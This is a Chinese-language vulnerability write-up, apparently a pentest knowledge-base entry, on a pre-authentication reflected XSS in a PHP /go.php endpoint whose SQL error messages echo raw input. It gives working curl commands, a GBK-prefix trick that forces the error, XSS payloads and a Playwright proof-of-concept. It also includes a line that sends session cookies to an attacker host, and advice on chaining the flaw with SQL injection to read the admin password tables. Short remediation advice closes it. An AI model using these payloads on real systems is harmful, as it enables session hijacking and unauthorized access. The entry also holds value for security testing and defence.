# /go.php SQL 报错回显未输出编码 → 预认证反射型 XSS（可读非 HttpOnly 的 PHPSESSID）

## 一句话原理
`/go.php` 未鉴权，把 `user`/`uid`（`kauser` 分支同理）直接拼进 SQL；SQL 报错时
PHP 把**整条 SQL（含用户输入原文）**写进响应体，`Content-Type: text/html`，
既没有 `htmlspecialchars()` 也没有 CSP：

```text
Invalid query：SELECT `tjid`  FROM `cn_admin` WHERE `username` = 'admin' and  `tjid` = '<USER_INPUT>' LIMIT 1
```

于是用户输入原样落入 HTML 解析器 —— 这是**输出编码缺失（output encoding validation）**，
在浏览器侧就是预认证反射型 XSS。而响应下发的 `PHPSESSID` 没有 `HttpOnly`，
`document.cookie` 可直接读出 ⇒ 会话劫持。

> 与同入口的 GBK 宽字节 SQL 注入（知识库 #731）是**同一个拼接点、两个不同的 vuln_class**：
> 那条讲取数（时间盲注），本条讲输出编码与 JS 执行面。两者互不替代，修复要求也不同
> （#731 要参数化 + 正确字符集；本条还要 `htmlspecialchars(..., ENT_QUOTES)` + `HttpOnly`）。

## 前置条件
1. 无需任何凭据 / 登录态，一个 GET 即可。
2. `display_errors=On`，存在「回显整条 SQL」的报错分支。
3. 数据库连接字符集为 GBK：payload 带 **GBK 残缺前缀** `%E5%A1%A1`（`塡`），
   拼进 SQL 后必然产生不合法的多字节序列而报错，从而走「回显整条 SQL」分支。
   （没有这个前缀时，字符串仍然合法，SQL 正常执行，什么也不回显。）
4. 用真实子域 URL（`w1/d1/g1`），**不要裸 IP + Host 头**（宝塔默认 vhost 会落到别的站）。
5. 同一 docroot 下多子域行为一致。

## 复现

### 1. 基线：确认回显上下文与 Cookie 属性
```bash
curl -sS -i --noproxy '*' \
  'http://w1.TARGET/go.php?user=admin&uid=%E5%A1%A1x'
```
```text
HTTP/1.1 200 OK
Content-Type: text/html
Set-Cookie: PHPSESSID=xxxxxxxx; path=/          ← 无 HttpOnly
Content-Length: 102

Invalid query：SELECT `tjid`  FROM `cn_admin` WHERE `username` = 'admin' and  `tjid` = '塡x' LIMIT 1
```
判据：正文里能看到**整条 SQL**，且 `uid` 的值逐字出现在 `'...'` 位置。

### 2. 判输出编码器（必须看原始字节，不能只看浏览器渲染）
```bash
PAY='%E5%A1%A1x%3Cimg%20src%3Dx%20onerror%3Dalert(document.domain)%3E'
curl -sS --noproxy '*' "http://w1.TARGET/go.php?user=admin&uid=$PAY" \
     -o x.html -w '%{http_code} %{size_download}\n'
cat -v x.html
```
```text
200 144
Invalid query：... `tjid` = '塡x<img src=x onerror=alert(document.domain)>' LIMIT 1
```
尖括号/引号逐字节原样 ⇒ 无 HTML 实体化。
若出现 `&lt;` `&gt;` `&quot;`，说明服务端已编码，本条不成立，收手。

参数侧同样可用（用于确认是整条 SQL 回显而非单一字段模板）：
```bash
curl -sS --noproxy '*' 'http://w1.TARGET/go.php?user=%E5%A1%A1x%3Cb%20id%3Dpwn%3Ehi%3C%2Fb%3E&uid=1'
# 正文含 <b id="pwn">hi</b>；浏览器里 document.getElementById('pwn') 非空 ⇒ 真被解析成元素
```

### 3. 浏览器真实执行（这一步才叫「XSS 成立」）
Playwright 起 headless Chrome，**必须** `--disable-features=HttpsUpgrades`，
直连目标（本例经流控代理），监听 `dialog`：

| 载荷（`uid=` 后） | 期望 |
|---|---|
| `%E5%A1%A1x%3Cimg%20src%3Dx%20onerror%3Dalert(document.domain)%3E` | DIALOG alert，message=`w1.TARGET` |
| `%E5%A1%A1x%3Cscript%3Ealert(document.domain)%3C%2Fscript%3E` | 同上，SCRIPTS=1 |
| `%E5%A1%A1x%3Csvg%20onload%3Dalert(document.domain)%3E` | 同上，SVG=1 |
| `user=` 侧放 `img onerror`（d1 子域） | message=`d1.TARGET` |

最小 Playwright 骨架：
```python
from playwright.sync_api import sync_playwright
url = ("http://w1.TARGET/go.php?user=admin&uid="
       "%E5%A1%A1x%3Cimg%20src%3Dx%20onerror%3Dalert(document.domain)%3E")
with sync_playwright() as p:
    b = p.chromium.launch(headless=True,
        args=["--disable-features=HttpsUpgrades", "--no-sandbox"])
    pg = b.new_page()
    pg.on("dialog", lambda d: (print("DIALOG", d.type, d.message), d.dismiss()))
    pg.goto(url, wait_until="load")
    pg.wait_for_timeout(1500)
    print("DOM_IMG:", pg.locator("img[src=x]").count())
    print("COOKIE:", pg.evaluate("document.cookie"))
    b.close()
```
判据：`DIALOG alert` 的 message 等于**该子域 host**（同源执行），且
`img[src=x]` 计数 ≥ 1；`document.cookie` 含明文 `PHPSESSID`。

### 4. 会话窃取可执行性
```js
// 同一浏览器上下文里可直接取到
document.cookie            // "PHPSESSID=xxxxxxxx"
// 实际利用即：new Image().src='//attacker/?c='+encodeURIComponent(document.cookie)
```
因为无 `HttpOnly`，脚本可读；受害者点开一条构造 URL 即丢失会话。

## 判据（三条齐了才算成立）
1. 基线响应回显**整条 SQL**，且参数原值出现在对应位置（拼接点 + `text/html`）。
2. 原始字节里 `<` `>` `"` **未实体化**（对照基线做差分，不要只看有没有报错）。
3. 真实浏览器在同源页面**弹出 dialog**（或等价的 DOM 落点被解析），
   且 `document.cookie` 能读出 `PHPSESSID`。

## 失败 / 误判常见原因
- **没有 `Invalid query：`**：`display_errors=Off`，报错分支不存在，本条不适用
  （改走时间盲注，见 KB #731）。
- **只有 `ERROR` 空正文 / 载荷被吞**：缺 GBK 残缺前缀，或前缀被 WAF 改写；
  也可用 `%bf%27` 之类让 SQL 必错。
- **浏览器 `net::ERR_BLOCKED_BY_CLIENT`**：这是 Chrome 把 `http://` 自动升级成
  `https://:443`（目标 443 关闭），**不是目标 WAF**；加
  `--disable-features=HttpsUpgrades` 后 HTTP 直连即正常。别据此判「被拦」。
- **响应头有 `script-src` CSP**：换不依赖内联脚本的向量（`onerror`/`onload` 属性）；
  本例无 CSP。
- **多子域只有部分命中**：用报错里的绝对路径确认 docroot 是否相同；本例 w1/d1/g1 一致。
- **只做了第 2 步**：尖括号原样回显只证明「未编码」，不证明「进入标签态可执行」，
  必须跑第 3 步。

## 影响与升级
- 会话劫持：`PHPSESSID` 无 `HttpOnly` → 直接读 Cookie（本条已证）。
- 配合同一拼接点的未鉴权 SQL 面（KB #731）可直接读 `cn_admin`/`cn_guan` 口令表：
  XSS 拿到的前台会话与后台/代理口令结合，可继续推进「后台权限」类硬指标。
- 修复：SQL 参数化 + `htmlspecialchars($e, ENT_QUOTES, 'GBK')` 后再输出，
  `Set-Cookie: ...; HttpOnly; SameSite=Lax`，并加 CSP。
